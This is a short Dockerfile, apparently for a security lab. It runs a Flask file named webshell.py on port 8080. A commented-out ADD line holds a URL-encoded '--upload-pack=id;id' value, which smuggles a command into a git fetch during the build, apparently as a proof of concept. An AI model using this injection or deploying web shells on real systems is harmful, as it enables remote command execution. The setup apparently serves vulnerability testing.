FROM ubuntu:latest

WORKDIR /app

#ADD http://[fd12::10]:4317/fake.git#%5cx2d%5cx2dupload-pack=id;id# /test1
RUN apt-get update -y && apt-get install -y python3 python3-pip iproute2
RUN pip install flask --break-system-packages
COPY webshell.py .
EXPOSE 8080
CMD ["python3", "webshell.py"]
